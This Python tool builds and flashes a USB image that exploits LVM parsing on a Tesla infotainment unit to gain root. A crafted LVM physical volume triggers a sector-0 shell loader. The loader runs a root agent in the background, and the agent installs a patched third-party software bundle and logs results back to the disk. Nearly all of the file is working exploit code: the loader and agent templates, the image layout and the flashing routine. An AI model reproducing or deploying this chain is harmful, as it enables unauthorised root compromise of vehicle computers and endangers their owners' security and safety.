#!/usr/bin/env python3
"""
USB LVM Root + PlaidBox offline installer tool for Tesla INFOZ (2026.26.300.12).

Flow:
  USB plugged into head unit -> udev 69-dm-lvm.rules -> lvm pvscan parses the
  malicious LVM2 PV on the USB (winning candidate B_66030, filter offset 0x66030)
  -> root shell script in LBA 0 runs -> loads root agent from LBA 131072 ->
  agent extracts the offline PlaidBox installer payload from LBA 262144 and
  installs PlaidBox (bundle V2.9.9, ECDSA P-256 verified).

Images:
  out/plaidbox_install.img   combined exploit + root + offline PlaidBox install
  out/root_verify.img        stage-1 root proof only (writes marker to LBA 131072)

Usage:
  python3 usb_lvm_tool.py build
  python3 usb_lvm_tool.py flash --disk /dev/disk12 --image out/plaidbox_install.img
  python3 usb_lvm_tool.py inspect --disk /dev/disk12
"""

import argparse
import gzip
import hashlib
import io
import json
import os
import re
import shutil
import subprocess
import sys
import tarfile
import time
from pathlib import Path

BASE = Path(__file__).resolve().parent
REPO = BASE.parent
ESP32_DIR = REPO / "esp32-lvm-gadget"
ASSETS = BASE / "assets"
OUT = BASE / "out"

SECTOR = 512
BASE_SIZE = 128 * 1024 * 1024  # 128 MiB virtual/devices PV size of B_66030

AGENT_LBA = 131072          # agent script (16 sectors = 8 KiB max)
STATUS_LBA = 131328         # 512 B status sector written by agent
LOG_LBA = 131584            # up to 64 KiB install log written by agent
PAYLOAD_LBA = 262144        # 128 MiB; offline payload tar.gz starts here
LOG_MAX = 65536
AGENT_MAX = 16 * SECTOR

ROOT_VERIFY_IMG = "root_verify.img"
INSTALL_IMG = "plaidbox_install.img"

INSTALL_PATCH_OLD = '''    plaidbox_download_resumable "$BUNDLE_URL" "$BUNDLE_TGZ" 1 "$BASE_URL"
    plaidbox_download_resumable "$SIG_URL" "$SIG_B64" 0 "$BASE_URL"'''
INSTALL_PATCH_NEW = '''    cp "${PLAIDBOX_OFFLINE_DIR:-/tmp/plaidbox-usb-offline}/bundle.tar.gz" "$BUNDLE_TGZ"
    cp "${PLAIDBOX_OFFLINE_DIR:-/tmp/plaidbox-usb-offline}/bundle.tar.gz.sig" "$SIG_B64"'''

LOADER_TEMPLATE = """#!/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
export PATH
D="$0"
[ -b "$D" ] || D=/dev/sda
export D
F=/tmp/.pbx$$.sh
dd if="$D" bs=512 skip=131072 count=16 2>/dev/null|head -c {agent_bytes} > "$F"||exit 0
[ -s "$F" ]||exit 0
if [ -x /usr/bin/setsid ];then
  /usr/bin/setsid /bin/sh "$F" </dev/null >/dev/null 2>&1&
else
  /bin/sh "$F" </dev/null >/dev/null 2>&1&
fi
exit 0
"""

AGENT_TEMPLATE = """#!/bin/sh
# PLAIDBOX-USB-AGENT
# Runs as root (loaded by the LVM PV payload in LBA 0). Self-contained, no ESP32/Wi-Fi.
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
export PATH
D="${{D:-/dev/sda}}"
LOG=/tmp/plaidbox-usb-install.log
STATUS_LBA={status_lba}
LOG_LBA={log_lba}
PAYLOAD_LBA={payload_lba}
PAYLOAD_BYTES={payload_bytes}

: > "$LOG"
{{
  echo "=== PLAIDBOX USB AGENT $(date 2>/dev/null) ==="
  echo "D=$D"
  id 2>&1
  uname -a 2>&1
}} >> "$LOG"

# Verify D is our USB; fall back to scanning /dev/sd? if needed.
if ! dd if="$D" bs=512 skip={agent_lba} count=1 2>/dev/null | grep -q "PLAIDBOX-USB-AGENT"; then
  for cand in /dev/sd?; do
    [ -b "$cand" ] || continue
    if dd if="$cand" bs=512 skip={agent_lba} count=1 2>/dev/null | grep -q "PLAIDBOX-USB-AGENT"; then
      D="$cand"
      break
    fi
  done
fi
echo "D_resolved=$D" >> "$LOG"

T=/tmp/plaidbox-usb-offline
rm -rf "$T"
mkdir -p "$T"
SECT=$(( (PAYLOAD_BYTES + 511) / 512 ))
dd if="$D" bs=512 skip=$PAYLOAD_LBA count=$SECT 2>/dev/null | head -c "$PAYLOAD_BYTES" > "$T/payload.tar.gz"

rc=99
if tar -xzf "$T/payload.tar.gz" -C "$T" >> "$LOG" 2>&1; then
  chmod +x "$T/install.sh" 2>/dev/null
  cd "$T" || true
  PLAIDBOX_OFFLINE_DIR="$T" PLAIDBOX_NO_CF_PREFER=1 /bin/bash "$T/install.sh" --popup >> "$LOG" 2>&1
  rc=$?
else
  echo "payload extract failed" >> "$LOG"
fi
echo "install rc=$rc" >> "$LOG"

# Persist completion status + log back onto the USB so macOS can read it after unplug.
{{
  echo "PLAIDBOX_USB_RESULT rc=$rc"
  echo "time=$(date 2>/dev/null)"
  id 2>&1
  uname -a 2>&1
  tail -n 10 "$LOG" 2>/dev/null
}} > /tmp/.pbxstatus 2>/dev/null
dd if=/tmp/.pbxstatus of="$D" bs=512 seek=$STATUS_LBA conv=notrunc,sync,fsync 2>/dev/null
head -c {log_max} "$LOG" 2>/dev/null | dd of="$D" bs=512 seek=$LOG_LBA conv=notrunc,sync,fsync 2>/dev/null
sync
"""


def run(cmd, check=True, **kw):
    print("+", " ".join(str(c) for c in cmd))
    return subprocess.run(cmd, check=check, **kw)


def sha256_file(p: Path) -> str:
    h = hashlib.sha256()
    with open(p, "rb") as f:
        for chunk in iter(lambda: f.read(1 << 20), b""):
            h.update(chunk)
    return h.hexdigest()


def ensure_assets():
    """Make sure offline installer assets exist and verify the official signature."""
    for name in ("install.sh", "pb_bundle.tar.gz", "pb_bundle.tar.gz.sig"):
        if not (ASSETS / name).exists():
            sys.exit(f"missing asset: {ASSETS / name}")
    verify_signature()


def verify_signature():
    install_sh = (ASSETS / "install.sh").read_text()
    m = re.search(r"-----BEGIN PUBLIC KEY-----.*?-----END PUBLIC KEY-----", install_sh, re.S)
    if not m:
        sys.exit("cannot find PlaidBox public key in install.sh")
    import base64
    pub = Path("/tmp/pb_pub.pem")
    pub.write_text(m.group(0) + "\n")
    sig = Path("/tmp/pb_bundle.sig")
    sig.write_bytes(base64.b64decode((ASSETS / "pb_bundle.tar.gz.sig").read_text().strip()))
    if shutil.which("openssl"):
        run(["openssl", "dgst", "-sha256", "-verify", str(pub), "-signature", str(sig),
             str(ASSETS / "pb_bundle.tar.gz")])
        print("PlaidBox bundle ECDSA P-256 signature OK")
    else:
        print("warning: openssl not found, skipped local signature verification")


def make_patched_installer() -> bytes:
    src = (ASSETS / "install.sh").read_text()
    if src.count(INSTALL_PATCH_OLD) != 1:
        sys.exit("failed to patch install.sh: download lines not uniquely found")
    patched = src.replace(INSTALL_PATCH_OLD, INSTALL_PATCH_NEW)
    return patched.encode()


def make_payload_tar() -> bytes:
    """Deterministic tar.gz with patched installer + official signed bundle."""
    files = {
        "install.sh": make_patched_installer(),
        "bundle.tar.gz": (ASSETS / "pb_bundle.tar.gz").read_bytes(),
        "bundle.tar.gz.sig": (ASSETS / "pb_bundle.tar.gz.sig").read_bytes(),
    }
    raw = io.BytesIO()
    with tarfile.open(fileobj=raw, mode="w") as tf:
        for name in ("install.sh", "bundle.tar.gz", "bundle.tar.gz.sig"):
            data = files[name]
            ti = tarfile.TarInfo(name)
            ti.size = len(data)
            ti.mtime = 0
            ti.mode = 0o755 if name == "install.sh" else 0o644
            ti.uid = ti.gid = 0
            tf.addfile(ti, io.BytesIO(data))
    gz = io.BytesIO()
    with gzip.GzipFile(fileobj=gz, mode="wb", mtime=0) as g:
        g.write(raw.getvalue())
    return gz.getvalue()


def build_agent(payload_bytes: int) -> bytes:
    text = AGENT_TEMPLATE.format(
        status_lba=STATUS_LBA,
        log_lba=LOG_LBA,
        payload_lba=PAYLOAD_LBA,
        payload_bytes=payload_bytes,
        agent_lba=AGENT_LBA,
        log_max=LOG_MAX,
    )
    data = text.encode()
    assert len(data) <= AGENT_MAX, f"agent too large: {len(data)} > {AGENT_MAX}"
    return data


def build_loader(agent_bytes: int) -> bytes:
    text = LOADER_TEMPLATE.format(agent_bytes=agent_bytes)
    data = text.encode()
    assert len(data) <= SECTOR, f"loader too large: {len(data)} > {SECTOR}"
    return data


def load_base_image() -> bytes:
    gz = ESP32_DIR / "B_66030_v3.img.gz"
    if not gz.exists():
        sys.exit(f"missing base image: {gz}")
    with gzip.open(gz, "rb") as f:
        data = f.read()
    if len(data) != BASE_SIZE:
        sys.exit(f"unexpected base image size: {len(data)}")
    return bytearray(data)


def cmd_build(args):
    ensure_assets()
    OUT.mkdir(exist_ok=True)

    base = load_base_image()

    # Stage 1 root-verification image: exact verified B_66030_v3 image.
    rv_path = OUT / ROOT_VERIFY_IMG
    rv_path.write_bytes(base)

    # Stage 2 combined image: same PV blob, custom loader + agent + offline payload.
    payload = make_payload_tar()
    agent = build_agent(len(payload))
    loader = build_loader(len(agent))

    img = bytearray(base)
    # Replace sector 0 (512 bytes) with our loader.
    img[0:SECTOR] = loader + b"\x00" * (SECTOR - len(loader))
    # Write agent script at LBA 131072 (zero padded to 16 sectors region; base is zeros there).
    off = AGENT_LBA * SECTOR
    region = agent + b"\x00" * (AGENT_MAX - len(agent))
    img[off:off + AGENT_MAX] = region
    # Append offline payload at LBA 262144 (= 128 MiB), 512-byte padded.
    assert len(img) == PAYLOAD_LBA * SECTOR
    payload_padded = payload + b"\x00" * ((-len(payload)) % SECTOR)
    img.extend(payload_padded)

    inst_path = OUT / INSTALL_IMG
    inst_path.write_bytes(img)

    manifest = {
        "version": 1,
        "created": time.strftime("%Y-%m-%dT%H:%M:%S%z"),
        "base_sha256": hashlib.sha256(base).hexdigest(),
        "plaidbox_bundle_sha256": sha256_file(ASSETS / "pb_bundle.tar.gz"),
        "layout": {
            "pv_blob_lba": 0,
            "agent_lba": AGENT_LBA,
            "agent_bytes": len(agent),
            "loader_bytes": len(loader),
            "status_lba": STATUS_LBA,
            "log_lba": LOG_LBA,
            "payload_lba": PAYLOAD_LBA,
            "payload_bytes": len(payload),
        },
        "images": {
            ROOT_VERIFY_IMG: {"size": len(base), "sha256": sha256_file(rv_path)},
            INSTALL_IMG: {"size": len(img), "sha256": sha256_file(inst_path)},
        },
    }
    (OUT / "manifest.json").write_text(json.dumps(manifest, indent=2) + "\n")

    print(f"built {rv_path} ({len(base)} bytes)")
    print(f"built {inst_path} ({len(img)} bytes)")
    print(f"agent={len(agent)}B loader={len(loader)}B payload={len(payload)}B")
    print(f"sha256({INSTALL_IMG})={manifest['images'][INSTALL_IMG]['sha256']}")


def disk_info(disk: str) -> dict:
    out = run(["diskutil", "info", "-plist", disk], check=True, capture_output=True).stdout
    import plistlib
    return plistlib.loads(out)


def raw_disk_node(disk: str) -> str:
    disk = disk.rstrip("/")
    if disk.startswith("/dev/rdisk"):
        return disk
    if disk.startswith("/dev/disk"):
        return "/dev/r" + disk[len("/dev/"):]
    sys.exit(f"unexpected disk node: {disk}")


def cmd_flash(args):
    disk = args.disk.rstrip("/")
    if not disk.startswith("/dev/disk"):
        # allow "disk12"
        disk = "/dev/" + disk
    info = disk_info(disk)
    if info.get("Internal") is True:
        sys.exit(f"refusing to write internal disk {disk}")
    external = bool(info.get("External")) or bool(info.get("RemovableMediaOrExternalDevice"))
    if not external:
        sys.exit(f"refusing to write non-external disk {disk}")
    dev_node = info.get("DeviceNode", disk)
    media_name = info.get("MediaName", "")
    size = int(info.get("TotalSize") or info.get("Size") or 0)
    print(f"target: {dev_node} ({media_name}, {size} bytes, external)")

    image = Path(args.image)
    if not image.is_absolute():
        image = BASE / image
    if not image.exists():
        sys.exit(f"image not found: {image}")
    img_size = image.stat().st_size
    print(f"image : {image} ({img_size} bytes)")
    if size and img_size > size:
        sys.exit("image larger than USB disk")

    raw = raw_disk_node(dev_node)

    # Unmount any volumes on the disk before raw write.
    run(["diskutil", "unmountDisk", dev_node], check=False)

    bs = "4m"
    if os.access(raw, os.W_OK):
        dd_cmd = ["dd", f"if={image}", f"of={raw}", f"bs={bs}", "conv=sync"]
    elif args.sudo:
        dd_cmd = ["sudo", "-A", "dd", f"if={image}", f"of={raw}", f"bs={bs}", "conv=sync"]
    else:
        sys.exit(f"no write permission to {raw}; re-run with --sudo")
    run(dd_cmd)
    run(["sync"], check=False)

    # Readback verification of the written image (direct read if permitted, else via sudo).
    local_hash = sha256_file(image)
    blocks = (img_size + 511) // 512
    remote_hash = None
    if os.access(raw, os.R_OK):
        h = hashlib.sha256()
        with open(raw, "rb") as fr:
            remain = img_size
            while remain > 0:
                b = fr.read(min(8 << 20, remain))
                if not b:
                    break
                h.update(b)
                remain -= len(b)
        remote_hash = h.hexdigest()
    elif shutil.which("sudo"):
        cp = subprocess.run(
            ["sudo", "-A", "sh", "-c",
             f"dd if={raw} bs=512 count={blocks} status=none | shasum -a 256"],
            capture_output=True, text=True)
        if cp.returncode == 0 and cp.stdout.strip():
            remote_hash = cp.stdout.split()[0]
        else:
            print("warning: could not read back device for verification:", cp.stderr.strip())
    if remote_hash is not None:
        if remote_hash != local_hash:
            sys.exit(f"readback verification FAILED: local={local_hash} device={remote_hash}")
        print(f"readback verified {img_size} bytes sha256={local_hash}")
    else:
        print("warning: readback skipped (no permission)")

    run(["diskutil", "eject", dev_node], check=False)
    print("flash complete; USB ejected.")


def read_raw(raw_node: str, offset: int, length: int) -> bytes:
    """Read bytes from a raw block device (uses sudo -A dd if direct open is denied)."""
    try:
        with open(raw_node, "rb") as f:
            f.seek(offset)
            return f.read(length)
    except PermissionError:
        pass
    block = 512
    blocks = (length + block - 1) // block
    cp = subprocess.run(
        ["sudo", "-A", "dd", f"if={raw_node}", "bs=512", f"skip={offset // block}",
         f"count={blocks}", "status=none"],
        capture_output=True)
    if cp.returncode != 0:
        sys.exit(f"cannot read {raw_node}: {cp.stderr.decode(errors='replace').strip()}")
    return cp.stdout[:length]


def cmd_inspect(args):
    disk = args.disk
    if not disk.startswith("/dev/"):
        disk = "/dev/" + disk
    raw = raw_disk_node(disk)
    info = disk_info(disk)
    size = int(info.get("TotalSize") or info.get("Size") or 0)
    print(f"device {raw} size={size}")

    # 1) install status sector
    status = read_raw(raw, STATUS_LBA * SECTOR, SECTOR).rstrip(b"\x00").decode("utf-8", "replace")
    if status.strip():
        print("--- install status (LBA 131328) ---")
        print(status)
    else:
        print("--- install status: empty ---")
    # 2) install log
    log = read_raw(raw, LOG_LBA * SECTOR, LOG_MAX).rstrip(b"\x00").decode("utf-8", "replace")
    if log.strip():
        print("--- install log (tail) ---")
        print("\n".join(log.splitlines()[-60:]))
    # 3) stage-1 marker at LBA 131072 (only meaningful for root_verify.img)
    marker = read_raw(raw, AGENT_LBA * SECTOR, SECTOR).rstrip(b"\x00").decode("utf-8", "replace")
    if marker.startswith("MARKER-"):
        print("--- stage1 root marker (LBA 131072) ---")
        print(marker.strip())
    elif marker.strip():
        print("--- LBA 131072 ---")
        print(marker.strip()[:200])


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    sub = ap.add_subparsers(dest="cmd", required=True)

    sub.add_parser("build", help="build root_verify.img and plaidbox_install.img")

    fl = sub.add_parser("flash", help="write an image to the USB disk and verify")
    fl.add_argument("--disk", required=True, help="USB disk, e.g. /dev/disk12")
    fl.add_argument("--image", default=f"out/{INSTALL_IMG}", help="image to write")
    fl.add_argument("--sudo", action="store_true", default=True, help="use sudo -A if needed")

    ins = sub.add_parser("inspect", help="read install status/log from USB after unplugging from car")
    ins.add_argument("--disk", required=True, help="USB disk, e.g. /dev/disk12")

    args = ap.parse_args()
    {"build": cmd_build, "flash": cmd_flash, "inspect": cmd_inspect}[args.cmd](args)


if __name__ == "__main__":
    main()
